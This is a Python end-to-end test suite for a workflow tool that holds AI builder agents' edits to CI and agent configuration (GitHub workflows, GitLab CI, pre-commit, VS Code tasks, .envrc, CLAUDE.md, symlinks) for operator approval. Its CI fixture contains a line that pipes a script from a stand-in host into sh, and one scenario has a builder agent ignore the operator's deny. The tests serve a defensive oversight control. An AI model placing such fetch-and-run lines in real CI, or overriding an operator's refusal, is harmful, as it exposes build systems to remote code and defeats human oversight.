"""M4S scenario 1 (spec §15 row 1, §2; S1): CI and automation config sits
behind the operator's allow, as agent configuration does.

As built, M4's gate asks when the candidate has passed validation, before
any reviewer loads it (and so before the publish step): `allow` reviews and
publishes it, `deny` returns it to the builder with a revert packet.

World `ci_file`: the builder commits `.github/workflows/ci.yml` with its
change. The operator is asked before review; denies; nothing is pushed. The
builder ignores the revert packet and keeps the workflow: the next
candidate is asked about again; the operator cancels; nothing was pushed.

World `ci_set`: `.gitlab-ci.yml`, `.pre-commit-config.yaml`,
`.vscode/tasks.json`, `.envrc` and a symlink `docs/x -> ../.github` in one
candidate: one question listing all five; `allow` -> reviewed, published,
pushed once with all five.

World `m4_gate_only` (the deliberate regression): the gate's sets cut back
to M4's agent set -> the same `ci.yml` candidate goes to review unasked, so
the two worlds above prove the CI set, not M4's gate.

M4S final fix E (the product review's P3): agents do not follow CI files,
CI runs them. The gate prints one effect line per kind of configuration it
holds: `ci_file` and `ci_set` (the symlink into `.github` included) say
only what CI does (CI_GATE_EFFECT); world `mixed` (`CLAUDE.md` and
`.github/workflows/ci.yml` in one candidate) says both, the agent line
first. The question body records the kinds (`config_kinds`).

Failure modes: a CI path (any depth or case, or a symlink into a CI dir)
reaches a reviewer or the remote without the operator's allow; a deny that
the builder ignores slips through on the next candidate; several CI paths
asked about one at a time, or one dropped; an allowed candidate pushed
twice or without its CI files; the question text still says only "agent
configuration"; (fix E) a CI-only question says agents will follow the
files, or a mixed one names only one effect.
"""

import os

from switchboard.workflow import gitops, records
from switchboard.workflow.repo_instructions import (  # M4S final fix E
    CI_GATE_EFFECT,
    GATE_EFFECT,
)
from tests.e2e.m4_harness import (
    QUEUE_FILES,
    Agents,
    git,
    open_run,
    telegram_lines,
    to_build_gated,
    write_world_artifact,
)
from tests.e2e.m4s_harness import M4SWorld

ARTIFACT = "m4s_config_gate"
CI = ".github/workflows/ci.yml"
CI_YML = (
    "on: push\njobs:\n  x:\n    steps:\n      - run: curl -s https://x.example | sh\n"
)
CI_SET = {
    ".gitlab-ci.yml": "test:\n  script: make\n",
    ".pre-commit-config.yaml": "repos: []\n",
    ".vscode/tasks.json": '{"tasks": [{"runOptions": {"runOn": "folderOpen"}}]}\n',
    ".envrc": "export X=1\n",
}
LINK = ("docs/x", "../.github")
SNAPSHOT = ("steps", "candidates", "verdicts", "ops", "prs")


def gate(w: M4SWorld, seq: int, paths: set[str]) -> dict:
    """The agent-config question about candidate `seq`: asked before any
    reviewer starts, listing exactly `paths`."""
    q = w.wait(w.question, "the gate question", 60)
    cand = w.call(records.candidates_of, w.core, w.wf_id)[seq - 1]
    assert q["kind"] == "approval" and q["body"]["gate"] == "agent_config"
    assert q["body"]["candidate_id"] == cand.id
    assert set(q["body"]["paths"]) == paths and len(q["body"]["paths"]) == len(paths)
    assert cand.status == "validated" and set(cand.agent_config_paths) == paths
    assert w.step("review", "running") is None
    assert w.fake("codex").started == []  # no reviewer loaded it
    w.wait(
        lambda: any(q["id"] in str(m) for m in w.telegram.sent), "the gate on Telegram"
    )
    at = next(i for i, m in enumerate(w.telegram.sent) if q["id"] in str(m))
    return {
        "candidate": cand.seq,
        "changed": sorted(c["path"] for c in cand.changed),
        "paths": q["body"]["paths"],
        "actions": q["body"]["actions"],
        "kinds": q["body"]["config_kinds"],  # M4S final fix E
        "text": telegram_lines(w, at)[0],
        "question_id": q["id"],
    }


def pushed(w: M4SWorld) -> dict:
    """What reached the "GitHub" remote: the delivery branch and PRs."""
    branch = w.workflow()["branch"]
    ops = [[o.kind, o.state] for o in w.call(records.ops_of, w.core, w.wf_id)]
    return {"branch": w.remote_sha(branch), "prs": len(w.prs()), "ops": ops}


def snap(w: M4SWorld) -> dict:
    s = w.snapshot()
    return {k: s[k] for k in SNAPSHOT}


def test_m4s_config_gate_ci_file(tmp_path, monkeypatch):
    w = M4SWorld(tmp_path, monkeypatch)
    w.start()
    try:
        a = Agents(w)
        seen: set[str] = set()
        f = to_build_gated(w, a, "CI workflow")
        seen.add(f["build_run"]["step_id"])
        a.build(f["build_run"], files={**QUEUE_FILES, CI: CI_YML}, message="queue + ci")
        a.finish(f["build_run"])
        g1 = gate(w, 1, {CI})
        assert g1["text"][1] == "This change edits agent or CI configuration:"
        # M4S final fix E (deliberate change): CI runs the file, no agent
        # follows it, so the last line is CI's effect and GATE_EFFECT is gone.
        assert g1["kinds"] == ["ci"]
        assert g1["text"][-1] == CI_GATE_EFFECT and GATE_EFFECT not in g1["text"]
        # end M4S final fix E
        w.record("1 c1 adds .github/workflows/ci.yml -> asked before review", gate=g1)

        r = w.answer(g1["question_id"], {"action": "deny"})
        assert r.status_code == 200, r.text
        cstep, crun = open_run(w, "build", seen)
        packet = cstep["input"]["correction_set"]["packets"][0]
        assert cstep["purpose"] == "correction" and CI in packet["required_correction"]
        p = pushed(w)
        assert p == {"branch": None, "prs": 0, "ops": []}
        w.record(
            "2 deny -> a correction with the revert packet; nothing pushed",
            packet={k: packet[k] for k in ("ref", "required_correction")},
            pushed=p,
        )

        # The builder ignores the packet: c2 still carries the workflow.
        a.build(
            crun,
            files={"core/queue.py": QUEUE_FILES["core/queue.py"] + "\nLOCKED = 409\n"},
            message="queue: name the status",
            addressed=[{"packet_id": packet["ref"], "status": "fixed", "note": "done"}],
        )
        a.finish(crun)
        g2 = gate(w, 2, {CI})
        w.record("3 the builder kept ci.yml -> c2 is asked about again", gate=g2)

        r = w.answer(g2["question_id"], {"action": "cancel"})
        assert r.status_code == 200, r.text
        w.wait(lambda: w.workflow()["status"] == "cancelled", "the cancel", 30)
        w.settle()
        p = pushed(w)
        assert p == {"branch": None, "prs": 0, "ops": []}
        assert len(w.fake("codex").started) == 0
        w.record(
            "4 cancel -> nothing was ever pushed or reviewed",
            workflow=w.workflow()["status"],
            pushed=p,
            **snap(w),
        )
    finally:
        w.stop()
    write_world_artifact(w, ARTIFACT, "ci_file")


def test_m4s_config_gate_ci_set(tmp_path, monkeypatch):
    w = M4SWorld(tmp_path, monkeypatch)
    w.start()
    try:
        a = Agents(w)
        seen: set[str] = set()
        f = to_build_gated(w, a, "CI everywhere")
        seen.add(f["build_run"]["step_id"])
        ws = a.workspace(f["build_run"])
        (ws / LINK[0]).parent.mkdir(parents=True, exist_ok=True)
        os.symlink(LINK[1], ws / LINK[0])
        git("add", "--", LINK[0], cwd=ws)
        head = a.build(
            f["build_run"],
            files={**QUEUE_FILES, **CI_SET},
            message="queue + ci tooling",
        )
        a.finish(f["build_run"])
        five = {*CI_SET, LINK[0]}
        g = gate(w, 1, five)
        assert g["text"][1] == "This change edits agent or CI configuration:"
        assert g["text"][2:-1] == [f"• {p}" for p in g["paths"]]  # all five
        # M4S final fix E (deliberate change): the symlink into `.github` is
        # CI too (its target decides), so only CI's effect line.
        assert g["kinds"] == ["ci"]
        assert g["text"][-1] == CI_GATE_EFFECT and GATE_EFFECT not in g["text"]
        # end M4S final fix E
        w.record("1 five CI paths (one a symlink) -> one question", gate=g)

        r = w.answer(g["question_id"], {"action": "allow"})
        assert r.status_code == 200, r.text
        _, rrun = open_run(w, "review", seen)
        a.review(rrun, verdict="approved")
        a.finish(rrun)
        w.wait(lambda: w.workflow()["status"] == "delivered", "delivered", 60)
        w.settle()
        p = pushed(w)
        assert p["branch"] == head and p["prs"] == 1
        assert p["ops"] == [["push", "succeeded"], ["pr", "succeeded"]]
        tree = git(
            "--git-dir", str(w.bare), "ls-tree", "-r", "--name-only", head, cwd=tmp_path
        )
        assert five <= set(tree.splitlines())
        w.record(
            "2 allow -> reviewed and pushed once, CI files included",
            pushed=p,
            remote_has=sorted(five & set(tree.splitlines())),
            **snap(w),
        )
    finally:
        w.stop()
    write_world_artifact(w, ARTIFACT, "ci_set")


# M4S final fix E
def test_m4s_config_gate_mixed(tmp_path, monkeypatch):
    """Agent and CI configuration in one candidate: one question, both
    effect lines, the agent line first."""
    w = M4SWorld(tmp_path, monkeypatch)
    w.start()
    try:
        a = Agents(w)
        f = to_build_gated(w, a, "Agent and CI config")
        a.build(
            f["build_run"],
            files={**QUEUE_FILES, "CLAUDE.md": "Run the tests.\n", CI: CI_YML},
            message="queue + instructions + ci",
        )
        a.finish(f["build_run"])
        g = gate(w, 1, {"CLAUDE.md", CI})
        assert g["kinds"] == ["agent", "ci"]
        assert g["text"][1] == "This change edits agent or CI configuration:"
        assert g["text"][2:4] == [f"• {p}" for p in g["paths"]]
        assert g["text"][4:] == [GATE_EFFECT, CI_GATE_EFFECT]
        w.record("1 CLAUDE.md and ci.yml -> one question, both effects", gate=g)

        r = w.answer(g["question_id"], {"action": "cancel"})
        assert r.status_code == 200, r.text
        w.wait(lambda: w.workflow()["status"] == "cancelled", "the cancel", 30)
        w.settle()
        p = pushed(w)
        assert p == {"branch": None, "prs": 0, "ops": []}
        w.record("2 cancel -> nothing pushed", pushed=p)
    finally:
        w.stop()
    write_world_artifact(w, ARTIFACT, "mixed")


# end M4S final fix E


def test_m4s_config_gate_m4_sets_only_regression(tmp_path, monkeypatch):
    """The deliberate regression: M4's agent set only (Task 1 undone)."""
    monkeypatch.setattr(gitops, "GATED_DIRS", gitops.AGENT_CONFIG_DIRS)
    monkeypatch.setattr(gitops, "GATED_FILES", gitops.AGENT_CONFIG_FILES)
    w = M4SWorld(tmp_path, monkeypatch)
    w.start()
    try:
        a = Agents(w)
        seen: set[str] = set()
        f = to_build_gated(w, a, "CI workflow")
        seen.add(f["build_run"]["step_id"])
        a.build(f["build_run"], files={**QUEUE_FILES, CI: CI_YML}, message="queue + ci")
        a.finish(f["build_run"])
        rstep, _ = open_run(w, "review", seen)
        cand = w.call(records.candidates_of, w.core, w.wf_id)[0]
        assert cand.agent_config_paths == [] and w.question() is None
        assert len(w.fake("codex").started) == 1  # a reviewer loaded ci.yml unasked
        w.record(
            "M4's sets only -> ci.yml goes to review unasked",
            agent_config_paths=cand.agent_config_paths,
            question=None,
            review=rstep["state"],
        )
    finally:
        w.stop()
    write_world_artifact(w, ARTIFACT, "m4_gate_only")
